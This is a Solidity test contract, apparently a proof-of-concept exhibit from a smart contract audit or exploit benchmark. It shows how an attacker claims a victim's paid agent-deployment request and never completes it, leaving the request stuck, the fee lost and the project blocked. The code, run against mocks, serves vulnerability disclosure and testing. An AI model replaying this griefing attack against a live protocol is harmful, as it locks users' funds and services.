// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_509_L02_r1 is ExhibitHarness {
    address private constant VICTIM = address(0xBEEF);
    address private constant ATTACKER = address(0xCAFE);
    uint256 private constant FEE = 100e18;
    bytes32 private constant PROJ = keccak256("paid-agent-project");

    function exploit() internal override {
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);

        _setupPayment();

        bytes32 requestID = _victimCreatesPaidAgent();

        _attackerPicksUpAndStalls(requestID);

        _assertStuckAndFeeLost(requestID);
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), FEE);
    }

    function _victimCreatesPaidAgent() private returns (bytes32 requestID) {
        mockToken.mint(VICTIM, FEE);

        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), FEE);

        vm.prank(VICTIM);
        requestID = blueprint.createAgentWithToken(
            PROJ,
            "base64Proposal",
            address(0),
            "server",
            address(mockToken)
        );
    }

    function _attackerPicksUpAndStalls(bytes32 requestID) private {
        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(PROJ, requestID);
        // Attacker intentionally never calls submitProofOfDeployment.
    }

    function _assertStuckAndFeeLost(bytes32 requestID) private {
        (BlueprintCore.Status status, address worker) = blueprint.requestDeploymentStatus(requestID);
        assertEq(uint256(status), uint256(BlueprintCore.Status.Pickup), "request not stuck in Pickup");
        assertEq(worker, ATTACKER, "attacker not assigned worker");

        assertEq(mockToken.balanceOf(VICTIM), 0, "victim fee not paid");
        assertEq(mockToken.balanceOf(blueprint.feeCollectionWalletAddress()), FEE, "fee not collected");

        // upgradeProject resets project request IDs but does not cancel the stuck request.
        vm.prank(VICTIM);
        blueprint.upgradeProject(PROJ);

        (BlueprintCore.Status statusAfter, address workerAfter) = blueprint.requestDeploymentStatus(requestID);
        assertEq(uint256(statusAfter), uint256(BlueprintCore.Status.Pickup), "stuck status was reset");
        assertEq(workerAfter, ATTACKER, "stuck worker was reset");

        // Victim cannot create a fresh deployment request for the same project.
        vm.expectRevert();
        vm.prank(VICTIM);
        blueprint.createProjectIDAndDeploymentRequest(PROJ, "newProposal", "server");
    }
}
